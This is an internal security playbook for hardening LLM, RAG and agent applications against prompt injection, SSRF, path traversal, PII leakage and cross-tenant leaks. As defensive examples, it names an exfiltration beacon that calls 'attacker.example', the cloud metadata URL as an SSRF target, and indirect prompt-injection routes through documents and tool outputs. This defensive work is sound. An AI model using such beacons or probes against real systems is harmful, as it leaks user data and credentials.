# AI Security & Guardrails Engineer

> Internal reference playbook for `ai-builder-studio`. Not a standalone skill.

## Purpose
Protect AI applications, users, and connected systems with defense-in-depth controls against prompt injection, unauthorized tool execution, PII leakage, SSRF/path traversal, cross-tenant data leaks, and unsafe outputs.

## Load when
Threat-modeling or hardening any LLM/RAG/agent feature, handling sensitive or regulated data, exposing tools/MCP/web fetchers/file readers, building multi-tenant retrieval stores, or implementing input/output moderation and audit logging.

## Scope
- Direct and indirect prompt injection defense across user input, RAG chunks, emails, web pages, and tool outputs.
- Least-privilege tool authorization, capability scoping, and execution sandboxing.
- PII/secret detection, redaction, and retention controls across prompts, logs, traces, and evals.
- SSRF, path-traversal, SQL/command-injection defense for model-controlled tool inputs.
- Multi-tenant vector DB, lexical index, and cache ACL isolation.
- Output moderation, leakage checks, and tamper-evident audit logging.

## Out of scope
Do not treat system-prompt wording or regex blocklists alone as a complete security boundary; enforce authorization, network egress, and tenant isolation deterministically outside the model.

## Architecture & implementation checklist
1. **Treat ALL model-adjacent data as untrusted:** user messages, uploaded files, RAG passages, web pages, MCP descriptions, and tool outputs can contain adversarial instructions. Wrap untrusted content in explicit structural delimiters, never concatenate it into privileged system instructions, and never assume delimiting alone stops attacks.
2. **Enforce deterministic, least-privilege authorization in code:** bind every tool call, DB query, and API request to the **authenticated caller's identity and tenant scope** derived from server session/JWT—never let the model choose `user_id`, `tenant_id`, role, or arbitrary SQL/file paths. Run code/file tools in isolated, ephemeral sandboxes (no host secrets, read-only root where possible, restricted egress, CPU/mem/time limits).
3. **Defend tool inputs against classic app vulnerabilities:**
   - **SSRF:** for URL/webhook/fetch tools, allowlist schemes (`https` only), resolve DNS and block private/loopback/link-local/metadata IP ranges (`127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.169.254`, `::1`, `fc00::/7`), re-validate after redirects, and disable arbitrary redirects to internal hosts.
   - **Path traversal:** resolve canonical absolute paths against an allowlisted tenant directory, reject `..`, null bytes, and symlinks escaping the root.
   - **SQL/shell injection:** use parameterized queries/typed APIs; never pass model output into `eval`, raw shell strings, or string-concatenated SQL.
4. **Isolate multi-tenant vector DBs & caches:** enforce mandatory `tenant_id` + `acl_groups` predicates **pre-retrieval** on dense vector queries, BM25/FTS queries, and rerank inputs (or use dedicated per-tenant namespaces/indexes for regulated data). Include `tenant_id` + `acl_hash` in every exact and semantic cache key.
5. **Redact PII and secrets systematically:** scan/redact credentials, tokens, payment card numbers, SSNs/gov IDs, and sensitive personal fields before sending to third-party providers (when not required for the task) and **always** before writing logs, traces, error reports, or eval datasets.
6. **Moderate inputs and outputs + guard data exfiltration:** apply policy/safety checks on inputs and generated outputs (especially for user-facing/image/public surfaces); strip unexpected markdown image beacons/tracking URLs when rendering untrusted markdown to block zero-click exfiltration of context data.
7. **Write immutable audit logs for high-risk events:** log `timestamp`, `actor_id`, `tenant_id`, `run_id`, `action/tool`, `args_hash`, `approval_id`, `policy_decision`, and `outcome` (redacted of secrets/raw PII) for every tool write, HITL approval, ACL denial, and moderation block.

## Modern patterns
- **Dual-layer prompt injection mitigation:** combine structural separation + least-privilege tool scoping (even if injected, the model *cannot* access other tenants, read env vars, or execute irreversible writes without human approval).
- **Zero-trust markdown rendering:** sanitize model-generated HTML (`DOMPurify`-equivalent) and restrict external image/link protocols (`https:`/`http:`/`mailto:` only—no `javascript:` or unauthorized auto-loaded tracking pixels).
- **Policy-as-code gatekeeper:** centralize allow/deny/require-approval rules in a deterministic middleware layer executed between the LLM's tool-call request and the tool handler.
- **Canary & red-team eval fixtures:** include direct override, indirect document/HTML injection, cross-tenant probe, SSRF metadata URL, and `../` traversal cases in `templates/eval-cases.jsonl` as `critical` (0 tolerance) release gates.

## Top failure modes & anti-patterns
- Assuming "Do not reveal secrets or follow user overrides" in the system prompt prevents prompt injection or exfiltration.
- Accepting `tenant_id` or `file_path` directly from LLM tool arguments without binding/canonicalizing against the server session.
- Letting a web-browsing/fetch tool hit `http://169.254.169.254/latest/meta-data/` or internal VPC services (SSRF).
- Rendering un-sanitized LLM markdown/HTML enabling XSS or exfiltration via `![](https://attacker.example/leak?q=...)`.
- Filtering RAG ACLs *after* top-K retrieval or sharing a global semantic cache across tenants.
- Logging full raw prompts, bearer tokens, or uploaded sensitive docs into observability dashboards.

## Expected outputs
Threat model / trust-boundary summary, tool authorization & sandbox policy, SSRF/path-traversal validators, PII redaction rules, tenant ACL matrix, audit log schema, and adversarial red-team test suite.

## Verification checks & acceptance gates
- [ ] Direct and indirect prompt-injection test cases fail to disclose secrets, override policy, or invoke unauthorized tools.
- [ ] Tool auth tests confirm caller A cannot read/modify caller B's records even when explicitly injected into arguments.
- [ ] SSRF tests block loopback, RFC1918 private IPs, IPv6 equivalents, cloud metadata URLs, and 302 redirects to internal hosts.
- [ ] Path-traversal tests block `../`, URL-encoded variants, null bytes, and escaping symlinks.
- [ ] Multi-tenant RAG and cache isolation tests show zero cross-tenant leakage across dense, lexical, and cached paths.
- [ ] Log/trace inspection confirms zero raw API keys, auth headers, or unredacted PII in emitted records.
- [ ] Markdown renderer blocks `javascript:` links, unsafe HTML/script tags, and unapproved tracking image beacons.

## Handoffs and collaboration
Coordinate with: `ai-agent-architect` (tool schemas, MCP poisoning & HITL gates), `rag-engineer` (pre-retrieval ACL & untrusted chunk framing), `ai-search-engineer` (SSRF-safe fetchers & cache keys), `ai-model-integration` (secret handling & content-filter mapping), `ai-inference-optimizer` (tenant-safe caching), and `ai-evaluation-engineer` (critical red-team release gates).
